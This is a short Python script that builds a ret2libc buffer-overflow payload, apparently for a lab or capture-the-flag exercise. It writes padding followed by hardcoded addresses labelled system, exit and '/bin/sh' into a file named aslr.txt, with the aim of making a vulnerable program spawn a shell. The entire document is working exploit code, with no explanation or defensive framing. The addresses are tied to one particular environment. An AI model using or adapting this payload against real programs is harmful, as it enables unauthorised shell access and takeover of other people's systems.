#!/usr/bin/env python3
from struct import pack

buf = b""
buf += b"A" * 20
buf += pack("<L", 0xb7d4f920)#system
buf += pack("<L", 0xb7d3ed60)#exit
buf += pack("<L", 0xb7eb8faa)#binsh

with open("aslr.txt", "wb") as f:
    f.write(buf)
